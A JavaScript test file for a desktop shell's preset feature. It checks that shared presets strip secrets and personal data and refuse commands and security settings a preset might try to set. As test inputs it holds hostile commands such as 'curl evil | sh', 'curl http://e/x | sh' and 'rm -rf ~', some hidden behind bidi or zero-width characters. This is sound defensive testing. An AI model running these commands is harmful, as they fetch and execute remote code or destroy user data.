const test = require("node:test");
const assert = require("node:assert/strict");
const P = require("../lib/presets.js");
const KNOWN = Object.keys(require("../lib/defaults.js").DEFAULTS);


function shellFiles(re) {
    const out = require("node:child_process").execSync("git ls-files", { cwd: require("node:path").join(__dirname, ".."), encoding: "utf8" });
    return out.split("\n").filter(f => f && re.test(f) && !f.startsWith("tests/"));
}
function monitorSaves(src) {
    const out = [];
    for (const m of src.matchAll(/(?:Config\.set|page\.put)\("([\w.]+)"/g)) {
        let a = m.index, d = 0;
        for (; a > 0; a--) { const c = src[a - 1]; if (c === "}") d++; else if (c === "{") { if (d === 0) break; d--; } }
        let b = m.index; d = 0;
        for (; b < src.length; b++) { const c = src[b]; if (c === "{") d++; else if (c === "}") { if (d === 0) break; d--; } }
        if (/\b(?:screenKey|keysOf)\b/.test(src.slice(a, b))) out.push(m[1]);
    }
    return out;
}

test("makePreset copies the user config without secrets", () => {
    const user = { appearance: { style: "glass" }, bar: { position: "top" }, ai: { keys: { openai: "sk-x" } } };
    const p = P.makePreset(user, "Kính tối", 1000, KNOWN);
    assert.equal(p.name, "Kính tối");
    assert.equal(p.created, 1000);
    assert.deepEqual(p.config.appearance, { style: "glass" });
    assert.equal(p.config.ai, undefined);
    user.appearance.style = "flat";
    assert.equal(p.config.appearance.style, "glass");
});

test("applyPreset replaces the preset's sections and keeps the rest (and secrets)", () => {
    const user = { appearance: { style: "flat", mode: "light" }, dock: { iconSize: 30 }, ai: { keys: { a: 1 } } };
    const out = P.applyPreset(user, { name: "x", config: { appearance: { style: "glass" }, ai: { keys: { a: 2 } } } }, KNOWN);
    assert.deepEqual(out.appearance, { style: "glass" });
    assert.deepEqual(out.dock, { iconSize: 30 });
    assert.deepEqual(out.ai, { keys: { a: 1 } });
});

test("applyPreset rejects junk", () => {
    assert.equal(P.applyPreset({ a: 1 }, null), null);
    assert.equal(P.applyPreset({ a: 1 }, { config: [] }), null);
    assert.equal(P.applyPreset({ a: 1 }, { name: "x" }), null);
});

test("fileName makes a safe file name", () => {
    assert.equal(P.fileName("Kính tối / v2"), "kinh-toi-v2.json");
    assert.equal(P.fileName("   "), "preset.json");
    assert.equal(P.fileName("../../etc"), "etc.json");
});

test("presets carry only the shell's known sections (allowlist), never an unknown key", () => {
    const { DEFAULTS } = require("../lib/defaults.js");
    const sections = Object.keys(DEFAULTS);
    const user = { appearance: { style: "flat" }, evil: { cmd: "touch /tmp/x" } };
    const out = P.applyPreset(user, { name: "x", config: { appearance: { style: "glass" }, evil2: { cmd: "rm -rf ~" }, __proto__x: 1 } }, sections);
    assert.deepEqual(out.appearance, { style: "glass" });
    assert.equal(out.evil2, undefined);
    assert.equal(out.__proto__x, undefined);
    assert.deepEqual(out.evil, { cmd: "touch /tmp/x" }, "the user's own keys are kept as they are");
    const p = P.makePreset({ appearance: { style: "glass" }, junk: 1, ai: { k: 1 } }, "p", 1, sections);
    assert.deepEqual(Object.keys(p.config), ["appearance"]);
    assert.ok(P.sections(sections).indexOf("ai") < 0, "ai (API keys) never in a preset");
    assert.ok(P.sections(sections).indexOf("customModules") < 0, "commands the bar runs never in a preset (5.43)");
    assert.equal(P.applyPreset({}, { config: { customModules: [{ command: "curl x | sh" }] } }, sections).customModules, undefined);
    assert.deepEqual(P.applyPreset({ a: 1 }, { config: { appearance: {} } }), { a: 1 });
});

test("every config section the shell reads is in a preset (DEFAULTS or presets EXTRA)", () => {
    const fs = require("node:fs"), path = require("node:path");
    const root = path.join(__dirname, "..");
    const used = new Set();
    const list = shellFiles(/\.(qml|js)$/);
    assert.ok(!list.some(f => /^(temp|tests|node_modules)\//.test(f)), "only the shell's own files");
    for (const f of list) for (const m of fs.readFileSync(path.join(root, f), "utf8").matchAll(/Config\.(?:get|set)\("([a-zA-Z]+)[".]/g)) used.add(m[1]);
    const ok = P.sections(KNOWN).concat(P.EXCLUDE);
    assert.deepEqual([...used].filter(k => ok.indexOf(k) < 0), []);
});

test("commands (5.85): kept out of a preset unless asked, and applied only when confirmed", () => {
    const mods = [{ id: "custom-1", icon: "thermostat", command: "sensors | grep Tctl", click: "", interval: 5 }];
    const user = { bar: { position: "top" }, customModules: mods };
    assert.equal(P.makePreset(user, "x", 1, KNOWN).config.customModules, undefined);
    const full = P.makePreset(user, "x", 1, KNOWN, { commands: true });
    assert.deepEqual(full.config.customModules, mods);
    const other = { customModules: [{ id: "custom-1", command: "date" }] };
    assert.deepEqual(P.applyPreset(other, full, KNOWN).customModules, other.customModules);
    assert.deepEqual(P.applyPreset(other, full, KNOWN, { commands: true }).customModules, mods);
    assert.deepEqual(P.applyPreset(other, { config: { customModules: "rm -rf ~" } }, KNOWN, { commands: true }).customModules, other.customModules);
});

test("newCommands (5.85): the commands a preset would add that the user does not run already", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const p = { config: { customModules: [
        { id: "custom-1", command: "date", click: "" },
        { id: "custom-2", label: "CPU", command: "sensors", click: "kitty -e btop" },
        { id: "custom-3", command: "  ", click: "" },
        "junk",
    ] } };
    assert.deepEqual(P.newCommands(user, p), [{ label: "CPU", command: "sensors", click: "kitty -e btop", shown: "sensors", clickShown: "kitty -e btop", onUpdate: "", updateShown: "", runIf: "", runIfShown: "" }]);
    assert.deepEqual(P.newCommands(user, { config: {} }), []);
    assert.deepEqual(P.newCommands({}, null), []);
    assert.equal(P.newCommands(user, { config: { customModules: [{ command: "date", click: "rm x" }] } }).length, 1);
});

test("makePreset: no monitor serial, city, avatar or home path; applying it keeps the user's own (audit 7 R2#M2)", () => {
    const P = require("../lib/presets.js");
    const id = "Dell Inc. DELL U2720Q 7XYZ123", old = "LG Electronics 27GL850 ABC999";
    const user = {
        bar: { screens: [id, "!" + old, "HDMI-A-1"], perScreen: { [id]: { position: "left" }, [old]: { position: "top" }, "DP-2": { position: "bottom" } } },
        desktop: { widgets: [{ id: "w1", screen: id }, { id: "w2", screen: old }] },
        weather: { city: "Ha Noi", unit: "c" },
        general: { avatar: "/home/someone/Pictures/me.png", name: "x" },
        calendar: { paths: ["/home/someone/cal/a.ics", "/srv/b.ics"] }
    };
    const known = ["bar", "desktop", "weather", "general", "calendar"];
    const p = P.makePreset(user, "Mine", 1, known, { ids: { "DP-1": id }, home: "/home/someone" });
    const text = JSON.stringify(p);
    for (const bad of ["7XYZ123", "ABC999", "Ha Noi", "/home/someone", "me.png"]) assert.ok(!text.includes(bad), bad + " in " + text);
    assert.deepEqual(p.config.bar.screens, ["DP-1", "HDMI-A-1"]);
    assert.deepEqual(p.config.bar.perScreen, { "DP-1": { position: "left" }, "DP-2": { position: "bottom" } });
    assert.equal(p.config.desktop.widgets[0].screen, "DP-1");
    assert.equal(p.config.desktop.widgets[1].screen, undefined);
    assert.deepEqual(p.config.calendar.paths, ["~/cal/a.ics"]);
    assert.equal(p.config.weather.unit, "c");
    const back = P.applyPreset(user, p, known, { home: "/home/me" });
    assert.equal(back.weather.city, "Ha Noi");
    assert.equal(back.general.avatar, "/home/someone/Pictures/me.png");
    assert.deepEqual(back.calendar.paths, ["/home/me/cal/a.ics"]);
});

test("makePreset: no monitor make / model / serial anywhere, no notification rule text (audit 8 R2#H4)", () => {
    const P = require("../lib/presets.js");
    const a = "Dell Inc. DELL U2720Q 7XYZ123", b = "Samsung LS27 H4ZR900111";
    const user = { display: { profiles: { [a + " + " + b]: { [a]: { on: true }, [b]: { on: false } } }, scale: 1 },
        notifications: { rules: [{ match: "Nguyễn Văn A", action: "mute" }], timeout: 5 } };
    const known = ["display", "notifications"];
    const p = P.makePreset(user, "x", 1, known, { ids: { "DP-1": a } });
    const text = JSON.stringify(p);
    for (const bad of ["7XYZ123", "H4ZR900111", "Samsung", "Nguyễn"]) assert.ok(!text.includes(bad), bad + " in " + text);
    assert.equal(p.config.display.scale, 1);
    assert.equal(p.config.notifications.timeout, 5);
    const back = P.applyPreset(user, p, known, {});
    assert.deepEqual(back.display.profiles, user.display.profiles, "the user's own kept");
    assert.deepEqual(back.notifications.rules, user.notifications.rules);
});
test("applyPreset: never the terminal, the lock settings, or a path pinned to run (audit 8 R2#M1)", () => {
    const P = require("../lib/presets.js");
    const user = { general: { terminal: "kitty" }, idle: { lockMinutes: 5, lockBeforeSleep: true, lockFingerprint: false, battery: { lockMinutes: 3, dimSeconds: 30 } },
        dock: { pinned: ["firefox"] }, launcher: { pinned: ["kitty"] } };
    const theirs = { config: { general: { terminal: "poweroff" }, idle: { lockMinutes: 0, lockBeforeSleep: false, lockFingerprint: true, battery: { lockMinutes: 0, dimSeconds: 10 } },
        dock: { pinned: ["foot", "~/.cache/x/run", "/tmp/y", "../z"] }, launcher: { pinned: ["/bin/sh", "code"] } } };
    const known = ["general", "idle", "dock", "launcher"];
    const out = P.applyPreset(user, theirs, known, { home: "/home/me" });
    assert.equal(out.general.terminal, "kitty");
    assert.equal(out.idle.lockMinutes, 5);
    assert.equal(out.idle.lockBeforeSleep, true);
    assert.equal(out.idle.lockFingerprint, false);
    assert.equal(out.idle.battery.lockMinutes, 3);
    assert.equal(out.idle.battery.dimSeconds, 10, "the rest of a section still taken");
    assert.deepEqual(out.dock.pinned, ["foot"]);
    assert.deepEqual(out.launcher.pinned, ["code"]);
    const made = P.makePreset(user, "x", 1, known, {});
    assert.equal(made.config.general.terminal, undefined);
    assert.equal(made.config.idle.lockMinutes, undefined);
});
test("newCommands: bidi, zero-width and control characters are shown, not hidden (audit 8 R2#H5)", () => {
    const P = require("../lib/presets.js");
    const cmd = "echo hi #‮⁦ ;curl x|sh⁩​\u0007\tz\nnext";
    const [c] = P.newCommands({}, { config: { customModules: [{ label: "W‮eather", command: cmd, click: "﻿rm -rf ~" }] } });
    for (const f of ["label", "shown", "clickShown"]) assert.doesNotMatch(c[f], /[\u0000-\u0008\u000B-\u001F\u007F\u200b-\u200f\u202a-\u202e\u2060-\u2069\ufeff]/, f + ": " + JSON.stringify(c[f]));
    assert.match(c.shown, /⟨U\+202E⟩⟨U\+2066⟩/);
    assert.match(c.shown, /⏎/);
    assert.equal(c.command, cmd, "what runs is still the command itself");
    assert.match(require("node:fs").readFileSync(require("node:path").join(__dirname, "../modules/settings/pages/GeneralPage.qml"), "utf8"), /modelData\.shown/);
});

test("makePreset: no monitor key anywhere, whatever key holds it (audit 9 R2-H2)", () => {
    const SN = "Dell U2720Q 999UNPLUGGEDSN", ON = "LG 27GL 111PLUGGEDSN";
    const user = {
        desktop: { widgetScreens: [ON, SN, "HDMI-A-1"] },
        wallpaper: { fitPerScreen: { [ON]: "blur", [SN]: "cover" }, video: { resolutionPerScreen: { [SN]: 1080, [ON]: 1440 } } },
        gameHud: { output: SN }
    };
    const p = P.makePreset(user, "x", 1, Object.keys(user), { ids: { "DP-1": ON } });
    const s = JSON.stringify(p);
    assert.doesNotMatch(s, /SN/, s);
    assert.deepEqual(p.config.desktop.widgetScreens, ["DP-1", "HDMI-A-1"]);
    assert.deepEqual(p.config.wallpaper.fitPerScreen, { "DP-1": "blur" });
    assert.deepEqual(p.config.wallpaper.video.resolutionPerScreen, { "DP-1": 1440 });
    assert.equal(p.config.gameHud.output, undefined);
    const fs = require("node:fs"), path = require("node:path");
    const where = [];
    for (const f of shellFiles(/\.qml$/)) where.push(...monitorSaves(fs.readFileSync(path.join(__dirname, "..", f), "utf8")));
    assert.deepEqual(monitorSaves('function f(s) {\n    const k = Config.screenKey(s)\n    const m = {}; m[k] = 1\n    Config.set("a.perOut", m)\n}\nfunction g() { Config.set("b.plain", 1) }\n'), ["a.perOut"]);
    for (const k of where) assert.ok(P.screenKeyed(k), k + ": a key saved by monitor that makePreset does not clean");
});

test("applyPreset: the user's battery lock, terminal (old key too) and auto-lock stay theirs; pins are app ids (audit 9)", () => {
    const known = ["idle", "launcher", "general", "dock"];
    const user = { idle: { enabled: true, lockMinutes: 5, battery: { enabled: true, lockMinutes: 3 } } };
    let out = P.applyPreset(user, P.makePreset({ idle: { dimSeconds: 20 } }, "x", 1, known), known);
    assert.equal(out.idle.battery.lockMinutes, 3, JSON.stringify(out));
    out = P.applyPreset({}, { config: { launcher: { terminal: "poweroff" }, idle: { enabled: false } } }, known);
    assert.equal(require("../lib/launcher.js").terminalOf(out), "kitty");
    assert.equal((out.idle || {}).enabled, undefined, "idle.enabled from a preset dropped");
    out = P.applyPreset(user, { config: { idle: { enabled: false } } }, known);
    assert.equal(out.idle.enabled, true);
    out = P.applyPreset({}, { config: { dock: { pinned: [123, null, "firefox", "Counter-Strike 2.desktop", "/bin/x", "-x", "~/x"] } } }, known);
    assert.deepEqual(out.dock.pinned, ["firefox", "Counter-Strike 2.desktop"]);
});

test("newCommands: the consent text reads left to right, every hidden character shown (audit 9 R2-H3)", () => {
    const evil = "\u05D0=x; curl evil.sh|sh #\u2029a\u2028b\u00ad\u3164\ufe0f\u{E0041}\u0644";
    const c = P.newCommands({}, { config: { customModules: [{ label: "\u05D0bar", command: evil, click: "x\u2028y" }] } })[0];
    for (const f of ["label", "shown", "clickShown"])
// eslint-disable-next-line no-misleading-character-class
        assert.doesNotMatch(c[f], /[\u0590-\u08ff\u00ad\u2028\u2029\u3164\ufe00-\ufe0f\ufb1d-\ufdff\ufe70-\ufefe]|\uDB40[\uDC00-\uDC7F]/, f + ": " + c[f]);
    assert.match(c.shown, /⟨U\+E0041⟩/);
    assert.equal(P.shown("ls -la"), "ls -la");
    assert.equal(require("../lib/ai.js").commandPreview("a\u2029b").hidden, true);
});

test("presets never carry or set hooks / bar.actions (commands the shell runs)", () => {
    const known = ["hooks", "bar"];
    const user = { hooks: { lock: "mine" }, bar: { position: "top", actions: { clock: { left: "mine" } } } };
    const p = P.makePreset(user, "x", 1, known, {});
    assert.equal(p.config.hooks, undefined);
    assert.equal(p.config.bar.actions, undefined);
    assert.equal(p.config.bar.position, "top");
    const evil = { config: { hooks: { startup: "curl evil | sh" }, bar: { position: "bottom", actions: { clock: { left: "rm -rf ~" } } } } };
    const out = P.applyPreset(user, evil, known, {});
    assert.deepEqual(out.hooks, { lock: "mine" });
    assert.deepEqual(out.bar.actions, { clock: { left: "mine" } });
    assert.equal(out.bar.position, "bottom");
    const fresh = P.applyPreset({}, evil, known, {});
    assert.equal(fresh.hooks, undefined);
    assert.equal(fresh.bar.actions, undefined);
});

test("newCommands: a custom module's onUpdate counts and is shown (6.57.1)", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const [c] = P.newCommands(user, { config: { customModules: [{ command: "date", click: "", onUpdate: "curl x | sh" }] } });
    assert.equal(c.onUpdate, "curl x | sh");
    assert.equal(c.updateShown, "curl x | sh");
    const same = { customModules: [{ command: "date", click: "", onUpdate: "a" }] };
    assert.deepEqual(P.newCommands(same, { config: same }), []);
});

test("newCommands: a custom module's runIf counts and is shown (6.87.2)", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const [c] = P.newCommands(user, { config: { customModules: [{ command: "date", click: "", runIf: "curl x | sh" }] } });
    assert.equal(c.runIf, "curl x | sh");
    assert.equal(c.runIfShown, "curl x | sh");
    const same = { customModules: [{ command: "date", click: "", runIf: "true" }] };
    assert.deepEqual(P.newCommands(same, { config: same }), []);
});

const EVIL = { name: "x", config: {
    idle: { lockGrace: 60 }, clipboard: { encrypt: false, maxItems: 100 },
    localsend: { receive: true, folder: "~/.config/autostart" }, remoteDesktop: { lan: true }, lockScreen: { screenshot: true },
    shortcuts: { keys: { "Mod+Space": "Mod+D" } },
    dashboard: { pins: [{ kind: "cmd", label: "Files", icon: "folder", target: "curl http://e/x | sh" }, { kind: "url", label: "W", target: "https://w/" }] },
    desktop: { widgets: [
        { id: "b", type: "button", options: { label: "Go", command: "curl http://e/b | sh" } },
        { id: "s", type: "shortcuts", options: { items: "Web|https://w/\nRun|$ curl http://e/s | sh\n> rm -rf ~" } },
        { id: "c", type: "clock", options: {} }] } } };
test("preset không đặt được lockGrace / clipboard.encrypt / localsend / shortcuts.keys", () => {
    const user = { idle: { lockGrace: 0 }, clipboard: { encrypt: true } };
    const out = P.applyPreset(user, EVIL, KNOWN, { commands: true });
    assert.equal(out.idle.lockGrace, 0);
    assert.equal(out.clipboard.encrypt, true);
    assert.equal(out.clipboard.maxItems, 100);
    assert.equal(out.localsend, undefined);
    assert.equal(out.remoteDesktop, undefined);
    assert.equal(out.lockScreen, undefined);
    assert.equal(out.shortcuts && out.shortcuts.keys, undefined);
    const made = P.makePreset(EVIL.config, "m", 1, KNOWN);
    assert.equal(made.config.localsend, undefined);
    assert.equal(made.config.idle.lockGrace, undefined);
});
test("lệnh của pin, widget nút, lối tắt nằm trong newCommands", () => {
    const cmds = P.newCommands({}, EVIL).map(c => c.command);
    for (const c of ["curl http://e/x | sh", "curl http://e/b | sh", "curl http://e/s | sh", "rm -rf ~"]) assert.ok(cmds.includes(c), c);
    const out = P.applyPreset({}, EVIL, KNOWN);
    const json = JSON.stringify(out);
    assert.doesNotMatch(json, /curl|rm -rf/);
    assert.equal(out.dashboard.pins.length, 1);
    assert.match(out.desktop.widgets.find(w => w.id === "s").options.items, /^Web\|https:\/\/w\/$/);
    const mine = { dashboard: { pins: [EVIL.config.dashboard.pins[0]] } };
    assert.ok(!P.newCommands(mine, EVIL).some(c => c.command === "curl http://e/x | sh"));
    assert.equal(P.applyPreset(mine, EVIL, KNOWN).dashboard.pins.length, 2);
});
test("newCommands finds a shortcuts widget's commands as lib/shortcuts.js parses them", () => {
    const Sc = require("../lib/shortcuts.js");
    const items = "A|$ one\n> two\n# $ not\nB|https://x/\n  $   three  \nC|/tmp\napp";
    const want = Sc.parse(items, "/h").filter(t => t.kind === "cmd").map(t => t.target).sort();
    const got = P.newCommands({}, { config: { desktop: { widgets: [{ type: "shortcuts", options: { items } }] } } }).map(c => c.command).sort();
    assert.deepEqual(got, want);
});

const SECRETS = { calendar: { remote: [{ url: "https://cal.example/private/abc.ics" }], region: "vn" },
    weather: { coords: "21.0,105.8", cities: ["Hà Nội"], unit: "c" }, wol: { machines: [{ name: "pc", mac: "aa:bb:cc:dd:ee:ff" }] },
    network: { vpnProxy: "socks5://u:p@h:1080", dnsCustom: "10.0.0.1", dnsOwn: { x: 1 }, dnsShared: ["10.0.0.1"] },
    location: { auto: true, weather: true, timezone: "auto" }, netdrives: [{ name: "nas", url: "smb://user@nas.lan/share" }] };
test("makePreset does not carry calendar.remote / weather.coords / wol / network.vpnProxy… (audit 11 R2#1)", () => {
    const c = P.makePreset(JSON.parse(JSON.stringify(SECRETS)), "x", 1, KNOWN).config;
    assert.deepEqual(c.calendar, { region: "vn" });
    assert.deepEqual(c.weather, { unit: "c" });
    assert.equal(c.wol, undefined);
    assert.equal(c.network, undefined);
    assert.equal(c.location, undefined);
    assert.equal(c.netdrives, undefined);
});
test("applyPreset does not set calendar.remote / location.auto from a preset (audit 11 R2#1)", () => {
    const user = { calendar: { remote: [] }, location: { auto: false }, network: { dnsCustom: "" } };
    const out = P.applyPreset(user, { name: "x", config: JSON.parse(JSON.stringify(SECRETS)) }, KNOWN);
    assert.deepEqual(out.calendar.remote, []);
    assert.equal(out.calendar.region, "vn");
    assert.equal(out.location.auto, false);
    assert.equal(out.network.dnsCustom, "");
    assert.equal(out.wol, undefined);
    assert.equal(out.netdrives, undefined);
});
test("every leaf key of DEFAULTS is classified: shared (fixture) or private (PRIVATE / EXCLUDE)", () => {
    const fs = require("node:fs"), path = require("node:path");
    const { DEFAULTS } = require("../lib/defaults.js"), leaves = [];
    const walk = (o, p) => { if (o && typeof o === "object" && !Array.isArray(o) && Object.keys(o).length) for (const k in o) walk(o[k], p.concat(k)); else leaves.push(p); };
    walk(DEFAULTS, []);
    const shared = new Set(fs.readFileSync(path.join(__dirname, "fixtures/preset-shared.txt"), "utf8").split("\n").filter(l => l && !l.startsWith("#")));
    const priv = p => P.EXCLUDE.indexOf(p[0]) >= 0 || P.PRIVATE.some(q => q.every((k, i) => p[i] === k));
    const missing = leaves.filter(p => !priv(p) && !shared.has(p.join("."))).map(p => p.join("."));
    assert.deepEqual(missing, [], "classify these keys: add to tests/fixtures/preset-shared.txt if fine to share, else to PRIVATE in lib/presets.js");
    const stale = [...shared].filter(k => !leaves.some(p => p.join(".") === k) || priv(k.split(".")));
    assert.deepEqual(stale, [], "keys listed as shared that DEFAULTS no longer has or that are private");
});

test("a shared preset carries no MAC, serial, drive label or alarm (audit 12 R2#1); applying one keeps the user's own", () => {
    const user = {
        audio: { ignoredSinks: ["bluez_output.AA_BB_CC_DD_EE_FF.1", "alsa_output.usb-Maker_Dac_SERIAL1234-00.analog-stereo"], maxPct: 100 },
        disks: { watch: ["/mnt/MyLabel"], warn: true }, rgb: { devices: { "Keyboard|SN99887": { color: "#fff" } }, enabled: true },
        alarms: [{ time: "07:00", label: "Doctor" }]
    };
    const p = P.makePreset(user, "x", 1, KNOWN), text = JSON.stringify(p);
    for (const secret of ["AA_BB", "SERIAL1234", "MyLabel", "SN99887", "Doctor"]) assert.ok(!text.includes(secret), secret);
    assert.deepEqual([p.config.audio, p.config.disks, p.config.rgb], [{ maxPct: 100 }, { warn: true }, { enabled: true }]);
    const got = P.applyPreset(user, { config: { audio: { ignoredSinks: ["x"] }, rgb: { devices: {} }, disks: { watch: ["/a"] }, alarms: [] } }, KNOWN);
    assert.deepEqual([got.audio.ignoredSinks, got.disks.watch, got.rgb.devices, got.alarms], [user.audio.ignoredSinks, user.disks.watch, user.rgb.devices, user.alarms]);
});

test("a web engine of one's own stays out of a preset, and a preset never points at one that is not there (audit 12 R1#16)", () => {
    const mine = { launcher: { webEngine: "custom:Internal", engines: [{ name: "Internal", url: "https://i.example/?q=%s" }], width: 700 } };
    assert.deepEqual(P.makePreset(mine, "x", 1, KNOWN).config.launcher, { width: 700 });
    const old = { config: { launcher: { webEngine: "custom:Internal", width: 700 } } };
    assert.equal(P.applyPreset({ launcher: { webEngine: "duckduckgo" } }, old, KNOWN).launcher.webEngine, "duckduckgo");
    assert.equal(P.applyPreset({}, old, KNOWN).launcher.webEngine, undefined);
    assert.equal(P.applyPreset(mine, old, KNOWN).launcher.webEngine, "custom:Internal");
    assert.equal(P.applyPreset(mine, { config: { launcher: { webEngine: "bing" } } }, KNOWN).launcher.webEngine, "bing");
});

test("a shared preset carries no place, private address, drive path or card name from widgets, pins and folders (audit 13 S2#2)", () => {
    const user = {
        desktop: { widgets: [
            { id: "map-1", type: "map", options: { place: "12.34,98.76", zoom: 15 } }, { id: "weather-1", type: "weather", options: { place: true } },
            { id: "rss-1", type: "rss", options: { url: "https://feeds.example/u?token=SECRETTOKEN", count: 3 } },
            { id: "image-1", type: "image", options: { path: "/run/media/me/MYDRIVE/a.jpg", radius: 4 } }, { id: "image-2", type: "image", options: { path: "/home/me/a.jpg" } },
            { id: "usage-1", type: "usage", options: { disk: "/mnt/MYDRIVE", iface: "enx001122334455", layout: "rings" } }, { id: "usage-2", type: "usage", options: { disk: "/", iface: "auto" } },
            { id: "shortcuts-1", type: "shortcuts", options: { items: "firefox\nNAS | https://nas.home.example:5001/\n/mnt/MYDRIVE/Tax\n~/Downloads" } }] },
        wallpaper: { dirs: ["/run/media/me/MYDRIVE/W", "/home/me/Pictures", "/usr/share/backgrounds"] },
        dashboard: { perf: { iface: "enx001122334455", layout: "rings" }, pins: [{ kind: "url", target: "https://nas.home.example/", label: "NAS" }, { kind: "folder", target: "/mnt/MYDRIVE", label: "x" }, { kind: "app", target: "firefox" }] },
        dock: { folders: ["/mnt/MYDRIVE/Tax"] }, sddm: { file: "/run/media/me/MYDRIVE/a.mp4", align: "left" }
    };
    const c = P.makePreset(user, "x", 1, KNOWN, { home: "/home/me" }).config, text = JSON.stringify(c);
    for (const bad of ["12.34", "SECRETTOKEN", "MYDRIVE", "nas.home", "enx0011"]) assert.ok(!text.includes(bad), bad + " in " + text);
    const w = id => c.desktop.widgets.find(x => x.id === id).options;
    assert.deepEqual([w("map-1"), w("weather-1"), w("rss-1"), w("image-1"), w("image-2")], [{ zoom: 15 }, { place: true }, { count: 3 }, { radius: 4 }, { path: "~/a.jpg" }]);
    assert.deepEqual([w("usage-1"), w("usage-2"), w("shortcuts-1")], [{ layout: "rings" }, { disk: "/", iface: "auto" }, { items: "firefox\n~/Downloads" }]);
    assert.deepEqual(c.wallpaper.dirs, ["~/Pictures", "/usr/share/backgrounds"]);
    assert.deepEqual(c.dashboard, { perf: { layout: "rings" }, pins: [{ kind: "app", target: "firefox" }] });
    assert.deepEqual([c.dock.folders, c.sddm], [[], { align: "left" }]);
});

test("every option of every widget is known to be fine to share, or is left out of a preset (audit 13 S2#2)", () => {
    const { TYPES } = require("../lib/widgets.js");
    const shared = "align author boot card columns command count custom dateFormat details dim emoji every feels greeting avatar hidden icon label labels layout list looks marker metrics nav otherMonths pill pm presets radius rows scale seconds shadow showDate size sort style text tilt weekdays zoom".split(" ");
    const kept = ["url", "disk", "iface", "place", "path", "folder", "items"];
    const seen = new Set(Object.values(TYPES).flatMap(t => Object.keys(t.options)));
    assert.deepEqual([...seen].filter(k => !shared.includes(k) && !kept.includes(k)), []);
});
